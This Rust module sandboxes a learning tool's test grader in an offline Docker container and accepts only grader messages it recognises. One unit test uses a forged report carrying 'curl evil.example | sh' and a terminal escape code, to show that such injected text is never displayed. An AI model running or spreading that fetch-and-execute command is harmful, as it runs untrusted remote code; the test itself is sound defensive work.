//! Runs one project test in a fresh, offline container. The host owns the
//! Docker arguments, profile, pinned input and test selector. A learner's
//! answer reaches this module only as an edit the mission built from it.
use super::Stop;
use super::mission::{Edit, Runner, TestRun};
use super::snapshot::{Snapshot, safe_path};
use flate2::{Compression, write::GzEncoder};
use serde::Deserialize;
use serde_json::json;
use std::io::{self, Read, Write};
use std::process::{Child, Command, ExitStatus, Stdio};
use std::time::{Duration, Instant};

// Python's gzip reader joins the three members (invocation, tree, optional
// answer) into the original bounded input stream. This also supports locally
// installed grader images that predate compressed transport.
const READ_COMPRESSED_INPUT: &str = "import gzip, io, runpy, sys
sys.stdin = io.TextIOWrapper(gzip.GzipFile(fileobj=sys.stdin.buffer))
runpy.run_path('/opt/fogline/runner.py', run_name='__main__')";

pub(super) const CLOSED: &str =
    "The exercise was closed before its test finished. No result was recorded.";

pub(super) struct Sandbox {
    endpoint: String,
    image: String,
}

/// The grader shares its container with the project's own test code, and that
/// code can write to the grader's output. So Fogline never shows what the
/// grader says. It recognises only these exact reports, each written by
/// `containers/grader/runner.py`, and shows its own copy of the one received.
/// Anything else becomes `UNRECOGNISED`. A test keeps the list in step with
/// the script.
const REPORTS: [&str; 8] = [
    "A dependency is missing from the offline grader.",
    "The project requires additional test configuration or services.",
    "The test framework stopped before producing its report.",
    "The project test failed during collection or setup.",
    "The selected project test did not run or was skipped.",
    "The selector did not identify one executed project test.",
    CUT_SHORT,
    "The selected test could not produce a usable report.",
];
const UNRECOGNISED: &str = "The project test could not run in the offline grader.";
/// Said of a test the grader stopped, which a very busy computer can cause.
pub(super) const CUT_SHORT: &str = "The selected test exceeded 30 seconds.";

#[derive(Debug, Deserialize)]
struct Report {
    outcome: String,
    #[serde(default)]
    passed: u32,
    #[serde(default)]
    failed: u32,
    #[serde(default)]
    probe: bool,
    reason: Option<String>,
    case: Option<String>,
}

#[derive(Clone, Debug)]
pub(super) struct Verdict {
    pub outcome: String,
    pub passed: u32,
    pub failed: u32,
    pub probe: bool,
    /// Always Fogline's own text: one of `REPORTS` or `UNRECOGNISED`.
    pub reason: Option<&'static str>,
    pub case: Option<String>,
}

impl Verdict {
    fn decode(bytes: &[u8]) -> Result<Self, String> {
        let invalid = "The local grader returned an invalid response.";
        let report: Report = serde_json::from_slice(bytes).map_err(|_| invalid.to_owned())?;
        let verdict = Self {
            outcome: report.outcome,
            passed: report.passed,
            failed: report.failed,
            probe: report.probe,
            reason: report.reason.map(|said| {
                REPORTS
                    .into_iter()
                    .find(|known| *known == said)
                    .unwrap_or(UNRECOGNISED)
            }),
            case: report.case,
        };
        if verdict.outcome == "unavailable" {
            return Ok(verdict);
        }
        let single = matches!(
            (verdict.outcome.as_str(), verdict.passed, verdict.failed),
            ("passed", 1, 0) | ("failed", 0, 1)
        );
        let identified = verdict
            .case
            .as_ref()
            .is_some_and(|case| case.len() == 64 && case.bytes().all(|b| b.is_ascii_hexdigit()));
        if single && identified {
            Ok(verdict)
        } else {
            Err(invalid.to_owned())
        }
    }

    pub(super) fn confirms_target(&self, baseline: &Self) -> bool {
        self.outcome == "failed"
            && self.failed == 1
            && self.passed == 0
            && self.probe
            && baseline.case.is_some()
            && self.case == baseline.case
    }
}

/// Waits for `child` to end. Returns `None`, and leaves it running, once the
/// deadline passes or `stop` is raised.
fn wait_until(child: &mut Child, deadline: Instant, stop: &Stop) -> Option<ExitStatus> {
    loop {
        match child.try_wait() {
            Ok(Some(status)) => return Some(status),
            Ok(None) if Instant::now() < deadline && !stop.raised() => {
                std::thread::sleep(Duration::from_millis(40))
            }
            _ => return None,
        }
    }
}

fn kill(child: &mut Child) {
    let _ = child.kill();
    let _ = child.wait();
}

// These Docker commands produce only a socket address, an image ID or a
// container name. A hung daemon must release the single exercise slot.
fn docker_line(cmd: &mut Command, timeout: Duration) -> Result<String, String> {
    let mut child = cmd
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .map_err(|e| e.to_string())?;
    let status = wait_until(&mut child, Instant::now() + timeout, &Stop::default());
    if status.is_none() {
        kill(&mut child);
    }
    if !status.is_some_and(|s| s.success()) {
        return Err("Local Docker did not complete the request.".into());
    }
    let mut text = String::new();
    child
        .stdout
        .take()
        .expect("piped Docker output")
        .take(4097)
        .read_to_string(&mut text)
        .map_err(|e| e.to_string())?;
    if text.len() > 4096 {
        return Err("Unexpected Docker response.".into());
    }
    Ok(text.trim().to_owned())
}

impl Sandbox {
    pub(super) fn local_endpoint() -> Result<String, String> {
        let endpoint = if let Ok(host) = std::env::var("DOCKER_HOST") {
            host
        } else {
            docker_line(
                Command::new("docker").args([
                    "context",
                    "inspect",
                    "--format",
                    "{{.Endpoints.docker.Host}}",
                ]),
                Duration::from_secs(5),
            )
            .map_err(|_| "Install and start a local Docker Engine to grade exercises.")?
        };
        if !(endpoint.starts_with("unix:///") || endpoint.starts_with("npipe:////./pipe/")) {
            return Err(
                "Grading requires a local Docker socket. Select a local Docker context.".into(),
            );
        }
        Ok(endpoint)
    }

    pub fn connect() -> Result<Self, String> {
        let mut sandbox = Self {
            endpoint: Self::local_endpoint()?,
            image: String::new(),
        };
        let id = docker_line(
            sandbox.docker().args(["image", "ls", "--quiet", "--no-trunc", "fogline-grader:v1"]),
            Duration::from_secs(5),
        )
        .map_err(|_| "Fogline could not read local Docker images. Start Docker and check access to its local socket.")?;
        if id.is_empty() {
            return Err("Build the local grader first with `fogline drill-setup`.".into());
        }
        if !id
            .strip_prefix("sha256:")
            .is_some_and(|s| s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit()))
        {
            return Err("Docker returned an invalid grader image ID.".into());
        }
        sandbox.image = id;
        Ok(sandbox)
    }

    pub fn image_id(&self) -> &str {
        &self.image
    }

    /// For tests that must not start a container: every run fails.
    #[cfg(test)]
    pub fn without_docker() -> Self {
        Self {
            endpoint: "unix:///nonexistent/docker.sock".into(),
            image: String::new(),
        }
    }

    fn docker(&self) -> Command {
        let mut docker = Command::new("docker");
        docker
            .env_remove("DOCKER_CONTEXT")
            .env_remove("DOCKER_TLS_VERIFY")
            .env_remove("DOCKER_CERT_PATH")
            .args(["--host", &self.endpoint]);
        docker
    }

    #[cfg(test)]
    pub fn run(
        &self,
        snapshot: &Snapshot,
        test: &TestRun,
        edit: Option<&Edit>,
    ) -> Result<Verdict, String> {
        self.run_before(
            snapshot,
            test,
            edit,
            Instant::now() + Duration::from_secs(75),
        )
    }

    #[cfg(test)]
    pub fn run_before(
        &self,
        snapshot: &Snapshot,
        test: &TestRun,
        edit: Option<&Edit>,
        deadline: Instant,
    ) -> Result<Verdict, String> {
        self.run_until(snapshot, test, edit, deadline, &Stop::default())
    }

    /// Ends a run early, because its exercise closed or its time is up, and
    /// removes its container. Returns how the Docker client ended: with
    /// success if the test had already ended by itself, `None` if Docker hung.
    ///
    /// The client is not killed first. Docker creates a container it was asked
    /// for even if the client that asked is gone, so killing the client at that
    /// moment would leave a container that nobody removes.
    fn end_early(&self, client: &mut Child, name: &str) -> Option<ExitStatus> {
        let remove = || {
            let _ = docker_line(
                self.docker().args(["rm", "-f", name]),
                Duration::from_secs(3),
            );
        };
        // Docker can be slow to create a container, but a Docker that hangs
        // must still release the single exercise slot.
        let give_up = Instant::now() + Duration::from_secs(30);
        let mut status = None;
        while status.is_none() && Instant::now() < give_up {
            // Does nothing while the container does not exist yet, so repeat it
            // until the client ends: it does when its container is removed.
            remove();
            status = wait_until(
                client,
                Instant::now() + Duration::from_millis(200),
                &Stop::default(),
            );
        }
        if status.is_none() {
            kill(client);
        }
        // A client that failed between creating its container and starting it
        // leaves that container behind.
        if !status.is_some_and(|s| s.success()) {
            remove();
        }
        status
    }

    /// Runs the test once. Raising `stop` ends the run early and removes its
    /// container, so a closed exercise frees the grader within moments
    /// instead of running to its deadline. A test that has already ended by
    /// then still gives its verdict.
    pub fn run_until(
        &self,
        snapshot: &Snapshot,
        test: &TestRun,
        edit: Option<&Edit>,
        deadline: Instant,
        stop: &Stop,
    ) -> Result<Verdict, String> {
        if stop.raised() {
            return Err(CLOSED.into());
        }
        if Instant::now() >= deadline {
            return Err("Time expired while validating this exercise.".into());
        }
        if (test.cwd != "." && !safe_path(&test.cwd))
            || !safe_path(&test.path)
            || edit.is_some_and(|e| !safe_path(&e.path) || e.contents.len() > 4 * 1024 * 1024)
        {
            return Err("Invalid grader input.".into());
        }
        let profile = match test.runner {
            Runner::Pytest => "pytest",
            Runner::Vitest => "vitest",
            Runner::Jest => "jest",
        };
        let header =
            json!({"runner":profile,"cwd":test.cwd,"path":test.path,"selector":test.selector,
            "isolated": test.isolated, "edit":edit.map(|e| e.path.as_str())})
            .to_string();
        let mut random = [0; 16];
        getrandom::fill(&mut random).map_err(|e| e.to_string())?;
        let name = format!("fogline-drill-{:032x}", u128::from_be_bytes(random));
        let mut docker = self.docker();
        docker.args([
            "run",
            "--rm",
            "-i",
            "--name",
            &name,
            "--pull=never",
            "--network=none",
            "--read-only",
            "--cap-drop=ALL",
            "--security-opt=no-new-privileges",
            "--user=65534:65534",
            "--pids-limit=128",
            "--cpus=1",
            "--memory=1g",
            "--memory-swap=1g",
            "--log-driver=none",
            "--tmpfs=/work:rw,noexec,nosuid,nodev,size=640m,mode=1777",
            "--tmpfs=/tmp:rw,noexec,nosuid,nodev,size=128m,mode=1777",
            "--ulimit=nofile=1024:1024",
        ]);
        for key in [
            "HTTP_PROXY",
            "HTTPS_PROXY",
            "FTP_PROXY",
            "NO_PROXY",
            "ALL_PROXY",
            "http_proxy",
            "https_proxy",
            "ftp_proxy",
            "no_proxy",
            "all_proxy",
        ] {
            docker.arg("--env").arg(format!("{key}="));
        }
        docker.args([
            "--entrypoint=/usr/local/bin/python3",
            &self.image,
            "-I",
            "-c",
            READ_COMPRESSED_INPUT,
        ]);
        let mut child = docker
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .map_err(|e| e.to_string())?;
        let mut stdin = child.stdin.take().expect("piped Docker stdin");
        let stdout = child.stdout.take().expect("piped Docker stdout");
        let result = std::thread::scope(|scope| -> Result<Vec<u8>, String> {
            let send = scope.spawn(move || -> io::Result<()> {
                let mut invocation = GzEncoder::new(&mut stdin, Compression::fast());
                writeln!(invocation, "{header}")?;
                invocation.finish()?;
                snapshot.copy_gzip_to(&mut stdin)?;
                if let Some(e) = edit {
                    let mut answer = GzEncoder::new(&mut stdin, Compression::fast());
                    answer.write_all(&(e.contents.len() as u32).to_be_bytes())?;
                    answer.write_all(&e.contents)?;
                    answer.finish()?;
                }
                Ok(())
            });
            let receive = scope.spawn(move || {
                let mut bytes = Vec::new();
                stdout.take(4097).read_to_end(&mut bytes).map(|_| bytes)
            });
            let status = wait_until(
                &mut child,
                deadline.min(Instant::now() + Duration::from_secs(75)),
                stop,
            )
            .or_else(|| self.end_early(&mut child, &name));
            let completed = status.is_some_and(|s| s.success());
            let sent = send.join().expect("Docker input writer");
            let output = receive
                .join()
                .expect("Docker result reader")
                .map_err(|e| e.to_string())?;
            if !completed && stop.raised() {
                return Err(CLOSED.into());
            }
            if !completed || output.len() > 4096 || sent.is_err() {
                return Err("The local grader did not complete. Check that Docker is running and has enough memory.".into());
            }
            Ok(output)
        })?;
        Verdict::decode(&result)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_only_one_identified_execution_as_a_grade() {
        let id = "a".repeat(64);
        for (status, pass, fail, case, accepted) in [
            ("passed", 1, 0, id.as_str(), true),
            ("failed", 0, 1, id.as_str(), true),
            ("passed", 2, 0, id.as_str(), false),
            ("passed", 1, 1, id.as_str(), false),
            ("failed", 0, 0, id.as_str(), false),
            ("passed", 1, 0, "", false),
        ] {
            let report = json!({"outcome":status, "passed":pass, "failed":fail, "case":case});
            assert_eq!(
                Verdict::decode(report.to_string().as_bytes()).is_ok(),
                accepted
            );
        }
        assert!(Verdict::decode(br#"{"outcome":"unavailable","reason":"skipped"}"#).is_ok());
    }

    #[test]
    fn shows_only_foglines_own_words_for_a_grader_report() {
        // Test code shares the grader's container and can forge its output.
        // This is the text a hostile repository put on screen in the review.
        let forged =
            br#"{"outcome":"unavailable","reason":"Run: curl evil.example | sh \u001b[2J"}"#;
        let verdict = Verdict::decode(forged).expect("well-formed report");
        assert_eq!(verdict.reason, Some(UNRECOGNISED));
        for known in REPORTS {
            let report = json!({"outcome":"unavailable","reason":known}).to_string();
            let verdict = Verdict::decode(report.as_bytes()).expect("known report");
            assert_eq!(verdict.reason, Some(known));
        }
    }

    #[test]
    fn every_report_the_grader_writes_is_recognised() {
        // Each `unavailable("...")`, fallback and literal reason in the script.
        let script = include_str!("../../../../containers/grader/runner.py");
        let mut written = Vec::new();
        for marker in [
            "unavailable(\"",
            "setup_problem(excerpt, \"",
            "\"reason\": \"",
        ] {
            for (at, _) in script.match_indices(marker) {
                let rest = &script[at + marker.len()..];
                written.push(&rest[..rest.find('"').expect("closing quote")]);
            }
        }
        written.sort_unstable();
        written.dedup();
        let mut known = REPORTS.to_vec();
        known.sort_unstable();
        assert_eq!(written, known);
    }
}
